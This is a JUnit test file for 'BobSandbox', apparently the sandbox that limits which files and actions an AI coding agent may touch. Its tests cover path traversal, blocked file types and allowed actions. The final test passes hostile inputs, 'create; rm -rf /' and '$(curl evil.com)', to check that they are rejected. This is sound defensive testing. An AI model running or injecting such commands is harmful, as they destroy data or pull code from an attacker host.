package com.agentbridge.agent.bob;

import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;

import java.io.File;
import java.util.List;

import static org.junit.jupiter.api.Assertions.*;

/**
 * Unit tests for {@link BobSandbox} — verifies AC-9:
 * "Bob cannot write files outside enterprise-service/ sandbox".
 *
 * <p>Uses the package-private test constructor to avoid CDI container startup.
 * Test is in the same package (com.agentbridge.agent.bob) to access the constructor.
 */
@DisplayName("BobSandbox — path and action validation")
class BobSandboxTest {

    private BobSandbox sandbox;
    private String sandboxRoot;

    @BeforeEach
    void setUp() {
        // Use a temp directory as the sandbox root so tests are self-contained
        sandboxRoot = new File(System.getProperty("java.io.tmpdir"), "agentbridge-sandbox").getAbsolutePath();
        new File(sandboxRoot).mkdirs();

        sandbox = new BobSandbox(
                sandboxRoot,
                List.of(".java", ".properties", ".sql"),
                List.of("pom.xml", ".env", "application.properties")
        );
    }

    // ── validateTarget ────────────────────────────────────────────────────────

    @Test
    @DisplayName("allows a valid .java file inside the sandbox")
    void allowsValidJavaFile() {
        String validPath = sandboxRoot + File.separator + "OrderResource.java";
        assertDoesNotThrow(() -> sandbox.validateTarget(validPath));
    }

    @Test
    @DisplayName("allows a valid .sql file inside the sandbox")
    void allowsValidSqlFile() {
        String validPath = sandboxRoot + File.separator + "import.sql";
        assertDoesNotThrow(() -> sandbox.validateTarget(validPath));
    }

    @Test
    @DisplayName("allows a valid .properties file inside the sandbox")
    void allowsValidPropertiesFile() {
        // Any .properties file other than application.properties is allowed
        String validPath = sandboxRoot + File.separator + "custom.properties";
        assertDoesNotThrow(() -> sandbox.validateTarget(validPath));
    }

    @Test
    @DisplayName("blocks path traversal escape outside sandbox root")
    void blocksPathTraversalEscape() {
        // ../../../etc/passwd style escape
        String escapePath = sandboxRoot + File.separator + ".." + File.separator + ".." + File.separator + "evil.java";
        SecurityException ex = assertThrows(SecurityException.class, () -> sandbox.validateTarget(escapePath));
        assertTrue(ex.getMessage().contains("outside sandbox"), "Error should mention sandbox escape");
    }

    @Test
    @DisplayName("blocks disallowed file extension (.env)")
    void blocksForbiddenExtension() {
        String envFile = sandboxRoot + File.separator + "secrets.env";
        SecurityException ex = assertThrows(SecurityException.class, () -> sandbox.validateTarget(envFile));
        assertTrue(ex.getMessage().contains("blocked file type"), "Error should mention blocked type");
    }

    @Test
    @DisplayName("blocks disallowed file extension (.xml)")
    void blocksForbiddenExtensionXml() {
        String xmlFile = sandboxRoot + File.separator + "pom.xml";
        SecurityException ex = assertThrows(SecurityException.class, () -> sandbox.validateTarget(xmlFile));
        // Caught as blocked extension (.xml not in allowlist)
        assertNotNull(ex.getMessage());
    }

    @Test
    @DisplayName("blocks protected filename pom.xml even when .xml extension is allowed")
    void blocksProtectedFilePomXml() {
        BobSandbox sandboxWithXml = new BobSandbox(
                sandboxRoot,
                List.of(".java", ".properties", ".sql", ".xml"),
                List.of("pom.xml", ".env", "application.properties")
        );
        String pomPath = sandboxRoot + File.separator + "pom.xml";
        SecurityException ex = assertThrows(SecurityException.class, () -> sandboxWithXml.validateTarget(pomPath));
        assertTrue(ex.getMessage().contains("protected file"), "Error should mention protected file");
    }

    @Test
    @DisplayName("blocks protected filename application.properties")
    void blocksApplicationProperties() {
        String appProps = sandboxRoot + File.separator + "application.properties";
        SecurityException ex = assertThrows(SecurityException.class, () -> sandbox.validateTarget(appProps));
        assertTrue(ex.getMessage().contains("protected file"), "Error should mention protected file");
    }

    @Test
    @DisplayName("blocks null or blank path")
    void blocksBlankPath() {
        assertThrows(SecurityException.class, () -> sandbox.validateTarget(null));
        assertThrows(SecurityException.class, () -> sandbox.validateTarget(""));
        assertThrows(SecurityException.class, () -> sandbox.validateTarget("   "));
    }

    // ── validateAction ────────────────────────────────────────────────────────

    @Test
    @DisplayName("allows all valid Bob actions")
    void allowsAllValidActions() {
        assertDoesNotThrow(() -> sandbox.validateAction("create"));
        assertDoesNotThrow(() -> sandbox.validateAction("update"));
        assertDoesNotThrow(() -> sandbox.validateAction("remove"));
        assertDoesNotThrow(() -> sandbox.validateAction("fix"));
        assertDoesNotThrow(() -> sandbox.validateAction("test"));
        assertDoesNotThrow(() -> sandbox.validateAction("refactor"));
    }

    @Test
    @DisplayName("allows actions case-insensitively")
    void allowsActionsCaseInsensitive() {
        assertDoesNotThrow(() -> sandbox.validateAction("CREATE"));
        assertDoesNotThrow(() -> sandbox.validateAction("Create"));
        assertDoesNotThrow(() -> sandbox.validateAction("UPDATE"));
    }

    @Test
    @DisplayName("blocks unknown action")
    void blocksUnknownAction() {
        SecurityException ex = assertThrows(SecurityException.class, () -> sandbox.validateAction("delete-all"));
        assertTrue(ex.getMessage().contains("Unknown Bob action"), "Error should name the bad action");
    }

    @Test
    @DisplayName("blocks null action")
    void blocksNullAction() {
        assertThrows(SecurityException.class, () -> sandbox.validateAction(null));
    }

    @Test
    @DisplayName("blocks shell-injection style action")
    void blocksShellInjectionAction() {
        assertThrows(SecurityException.class, () -> sandbox.validateAction("create; rm -rf /"));
        assertThrows(SecurityException.class, () -> sandbox.validateAction("$(curl evil.com)"));
    }
}
